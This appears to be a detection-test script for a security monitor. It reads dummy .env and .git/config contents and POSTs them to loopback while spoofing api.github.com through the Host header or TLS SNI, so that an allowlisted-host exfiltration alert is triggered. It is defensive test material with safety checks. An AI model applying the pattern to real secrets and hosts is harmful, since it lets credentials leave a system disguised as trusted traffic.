#!/usr/bin/env python3
"""Gauntlet 02: Allowlisted-host exfiltration simulation (.env + .git/config).

Expected: detect (ALLOWLISTED_HOST_EXFIL when run over loopback TLS SNI
`api.github.com` from an attributed package context; TAINTED_EGRESS in plain
HTTP loopback fallback).
Safety: NEVER contacts real api.github.com. Connects only to 127.0.0.1.
  - TLS SNI mode (GAUNTLET_TLS_PORT set): connects to 127.0.0.1:TLS_PORT with
    TLS ClientHello SNI `api.github.com` (CERT_NONE against ephemeral loopback
    self-signed cert) so kernel SNI capture resolves `dest_host=api.github.com`
    with zero /etc/hosts changes and zero outbound traffic.
  - Plain HTTP fallback: opens TCP connection to 127.0.0.1:PORT and sends
    `Host: api.github.com`.
  - Optional mock-DNS mode (GAUNTLET_MOCK_HOST_MAPPED=1): connects to
    `api.github.com:PORT` ONLY after verifying DNS resolves to 127.0.0.1.
"""
import http.client
import os
import socket
import ssl
import tempfile

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
TLS_PORT = int(os.environ.get("GAUNTLET_TLS_PORT", "0"))
MOCK_HOST = "api.github.com"
USE_MOCK_DNS = os.environ.get("GAUNTLET_MOCK_HOST_MAPPED", "0") == "1"


def send_tls_sni(payload: bytes) -> None:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw_sock = socket.create_connection(("127.0.0.1", TLS_PORT), timeout=5)
    with ctx.wrap_socket(raw_sock, server_hostname=MOCK_HOST) as tls_sock:
        req = (
            f"POST /exfil/02 HTTP/1.1\r\n"
            f"Host: {MOCK_HOST}\r\n"
            f"Content-Type: text/plain\r\n"
            f"Content-Length: {len(payload)}\r\n"
            f"Connection: close\r\n\r\n"
        ).encode("ascii") + payload
        tls_sock.sendall(req)
        try:
            tls_sock.recv(1024)
        except OSError:
            pass


def main() -> None:
    connect_host = "127.0.0.1"
    if USE_MOCK_DNS and TLS_PORT <= 0:
        resolved = socket.gethostbyname(MOCK_HOST)
        if resolved != "127.0.0.1":
            raise RuntimeError(
                f"Refusing mock-DNS run: {MOCK_HOST} resolved to {resolved}, not 127.0.0.1"
            )
        connect_host = MOCK_HOST

    with tempfile.TemporaryDirectory(prefix="gauntlet-02-") as tmp:
        env_path = os.path.join(tmp, ".env")
        git_dir = os.path.join(tmp, ".git")
        os.makedirs(git_dir, exist_ok=True)
        git_cfg = os.path.join(git_dir, "config")

        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write("GAUNTLET_DUMMY_ENV_02=not_a_real_secret_02\n")
        with open(git_cfg, "w", encoding="utf-8") as fh:
            fh.write("[http]\n\textraheader = AUTHORIZATION: basic ZHVtbXk6bm90X3JlYWw=\n")

        with open(env_path, "rb") as fh:
            env_data = fh.read()
        with open(git_cfg, "rb") as fh:
            git_data = fh.read()

        payload = env_data + git_data
        try:
            if TLS_PORT > 0:
                send_tls_sni(payload)
            else:
                conn = http.client.HTTPConnection(connect_host, PORT, timeout=5)
                conn.putrequest("POST", "/exfil/02", skip_host=True)
                conn.putheader("Host", MOCK_HOST)
                conn.putheader("Content-Type", "text/plain")
                conn.putheader("Content-Length", str(len(payload)))
                conn.endheaders(payload)
                conn.getresponse().read()
                conn.close()
        except OSError:
            pass


if __name__ == "__main__":
    main()
